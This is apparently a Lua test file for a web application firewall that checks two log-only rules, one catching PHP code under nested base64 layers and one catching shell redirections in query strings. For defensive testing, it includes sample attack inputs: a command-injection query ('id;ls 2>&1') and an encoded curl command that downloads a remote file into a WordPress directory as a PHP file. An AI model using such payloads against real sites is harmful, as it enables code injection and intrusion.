-- Rules 338 (rule_b64_nested) and 339 (rule_cmd_payload_shell_redirect), both
-- logonly: a payload under a second base64 layer, and a shell redirection in
-- the query. The PHP in the bodies only prints a word.

local B64 = dofile("scripts/tests/cfm_b64.lua")
_G.ngx = {
  now = function() return 1000 end, decode_base64 = B64.decode, log = function() end,
  ERR = 0, WARN = 1, INFO = 2,
}
package.path = "configs/lua/?.lua;" .. package.path
local waf = require("cfm_waf")
local det = require("cfm_waf_detectors")

local fails = 0
local function check(cond, msg)
  if cond then return end
  fails = fails + 1
  io.stderr:write("FAIL: " .. msg .. "\n")
end
local function enc(s) return (s:gsub("[^%w]", function(c) return ("%%%02X"):format(c:byte()) end)) end
local FORM, JSON = "application/x-www-form-urlencoded", "application/json"

local n = 0
local function run(id, t)
  n = n + 1
  local args, b, method = t.args or "", t.body or "", t.method or (t.body and "POST" or "GET")
  local _, _, _, action, hits = waf.check({
    uri = "/index.php", args = args, raw_uri = "/index.php" .. (args ~= "" and ("?" .. args) or ""),
    method = method, ip = "203.0.113." .. (n % 250 + 1), host = "shop.example.gr", body = b, cookie = "",
    headers = {
      ["User-Agent"] = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0 Safari/537.36",
      ["Accept"] = "*/*", ["Accept-Language"] = "el", ["Referer"] = "https://shop.example.gr/",
      ["Content-Type"] = t.body and (t.ct or FORM) or nil, ["Content-Length"] = t.body and tostring(#b) or nil,
    },
  })
  for _, h in ipairs(hits or {}) do if h.waf_rule_id == id then return h.reason, h.action, action end end
  return nil, nil, action
end
local function fires(id, t, reason, label)
  local r, a = run(id, t)
  check(r == reason and a == "logonly", label .. ": want " .. reason .. " logonly (got " .. tostring(r) .. " " .. tostring(a) .. ")")
end
local function clean(id, t, label)
  local r = run(id, t)
  check(r == nil, label .. ": must not fire (got " .. tostring(r) .. ")")
end

-- ── 338 ─────────────────────────────────────────────────────────────────────
local OPENER = "WAF_B64_INJECT:NESTED_PHP_OPENER"
local php = B64.encode("<?php echo 'cfm-test'; ?>")
local inner = B64.encode([[{"task":"save","data":"]] .. php .. [["}]])
fires(338, { body = "data=" .. enc(inner) }, OPENER, "a form field")
fires(338, { body = "a=1&data=" .. inner:gsub("%+", "%%2B") }, OPENER, "a form field, `/` and `=` as they are")
fires(338, { body = "data=" .. enc((inner:gsub("+", "-"):gsub("/", "_"))) }, OPENER, "base64url")
fires(338, { body = [[{"a":{"b":"]] .. inner:gsub("/", "\\/") .. [["}}]], ct = JSON }, OPENER, "a JSON string")
fires(338, { body = [[{"b":"]] .. inner .. [["}]], ct = "text/plain" }, OPENER, "JSON under another type")
fires(338, { args = "data=" .. enc(inner) }, OPENER, "the query")
fires(338, { body = "data=" .. enc(B64.encode(php .. ("x"):rep(8))) }, OPENER, "the opener at the start")
do
  local mp = "--b1\r\nContent-Disposition: form-data; name=\"d\"\r\n\r\n" .. inner .. "\r\n--b1--\r\n"
  fires(338, { body = mp, ct = "multipart/form-data; boundary=b1" }, OPENER, "a multipart field")
end
do
  local cmd = B64.encode([[{"cmd":"curl -s -o wp-includes\/cfm-test.php https:\/\/example.net\/a.txt"}]])
  local r, a = run(338, { body = "x=" .. enc(cmd) })
  check(r and r:find("^WAF_B64_INJECT:NESTED_SHELL_") and a == "logonly", "331's command in the decoded text (got " .. tostring(r) .. ")")
end
do
  local wrapped = inner:gsub(("."):rep(40), "%0\r\n")
  fires(338, { body = "data=" .. enc(wrapped) }, OPENER, "wrapped base64")
  fires(338, { body = [[{"b":"]] .. wrapped:gsub("\r\n", "\\r\\n") .. [["}]], ct = JSON }, OPENER, "wrapped base64 in JSON")
  fires(338, { body = [["]] .. inner .. [["]], ct = JSON }, OPENER, "a bare JSON string")
  -- cut by the edge: every length the base64 can be left with
  local long = enc(B64.encode([[{"d":"]] .. php .. [[","e":"]] .. ("x"):rep(400) .. [["}]]))
  for at = 300, 303 do fires(338, { body = "d=" .. long:sub(1, at) }, OPENER, "cut at " .. at) end
  local up = B64.encode([[{"cmd":"CURL -s -o wp-includes\/cfm-test.PHP https:\/\/example.net\/a.txt"}]])
  check((run(338, { body = "x=" .. enc(up) }) or ""):find("NESTED_SHELL_", 1, true), "331's reader gets lower case")
end
clean(338, { body = [[{"b":"]] .. inner:gsub("=+$", "") .. [[.tail, not base64"}]], ct = JSON }, "base64 that only starts a JSON string")
fires(338, { body = [[{"b":"{\"c\":\"]] .. inner .. [[\"}"}]], ct = JSON }, OPENER, "JSON inside a JSON string")
fires(338, { body = [[{"b":"]] .. inner:gsub("=+$", ""), ct = JSON }, OPENER, "a JSON string ended by the edge's cut")
clean(338, { body = "d=" .. B64.encode("PD9waHAg") }, "too short to hold code")
clean(338, { body = "data=" .. enc(B64.encode("<?php echo 'one layer, 438 and 304 read it, not this rule'; ?>")) }, "one layer")
clean(338, { body = "data=" .. enc(B64.encode([[{"items":[1,2,3],"title":"Ένα προϊόν","html":"<b>x</b>"}]])) }, "a base64 JSON state")
clean(338, { body = "data=" .. enc(B64.encode([[{"img":"xxPD9waHAyy","t":"0123456789"}]])) }, "the letters inside other base64")
clean(338, { body = "data=" .. enc("data:image/png;base64," .. inner) }, "a data: URI is not pure base64")
clean(338, { body = "token=" .. ("a1B2"):rep(40) }, "a long token")
clean(338, { body = "comment=" .. enc("see " .. php .. " for the code, it is long enough to read") }, "prose")

-- ── 339 ─────────────────────────────────────────────────────────────────────
local OUT, NUL = "WAF_CMD_PAYLOAD:PAY_REDIR_STDOUT", "WAF_CMD_PAYLOAD:PAY_REDIR_NULL"
fires(339, { args = "c=id%202%3E%261" }, OUT, "encoded")
fires(339, { args = "c=id+2>%261" }, OUT, "`+` and a raw >")
fires(339, { args = "c=id;ls%202%3E&1" }, OUT, "a raw &")
fires(339, { args = "q=find%20.%20-name%20x%202%3E%2Fdev%2Fnull" }, NUL, "to /dev/null")
fires(339, { args = "q=ls+2>+/dev/null" }, NUL, "a blank after the >")
fires(339, { args = "pad=" .. ("x"):rep(3000) .. "&c=id%202%3E%261" }, OUT, "behind 3 KB of padding")
clean(339, { args = "q=price%202%3E1" }, "a comparison")
clean(339, { args = "q=12%3E%261" }, "a number ending in 2")
clean(339, { args = "q=2%3E%2610" }, "another number after the &")
clean(339, { args = "q=2%3E%2Fdev%2Fnullable" }, "a longer word")
clean(339, { body = "comment=" .. enc("run it with 2>&1 to see the errors") }, "a comment: the query only")

check(waf.get_config().rule_b64_nested == "logonly", "338 ships logonly")
check(waf.get_config().rule_cmd_payload_shell_redirect == "logonly", "339 ships logonly")
check(det.detect_b64_nested("post", nil, nil, nil) == nil and det.detect_query_shell_redirect(nil) == nil, "nil inputs are clean")

-- The worst bodies the edge hands them stay cheap (a loose bound: CI is slow).
for name, b in pairs({
  quotes = "[" .. ('"'):rep(32700), short = '["' .. (("A"):rep(41) .. '","'):rep(740),
  plain = "a=" .. ("A"):rep(32760), openers = "a=" .. B64.encode((" printf"):rep(3500)):sub(1, 32760),
}) do
  local t0 = os.clock()
  for _ = 1, 5 do det.detect_b64_nested("post", "", b, { ["content-type"] = b:sub(1, 1) == "[" and JSON or FORM }) end
  check(os.clock() - t0 < 1, "338 on " .. name .. ": " .. (os.clock() - t0) / 5 .. " s a body")
end

if fails > 0 then
  io.stderr:write(fails .. " failure(s)\n")
  os.exit(1)
end
print("cfm_waf_nested_shell_test: ok")
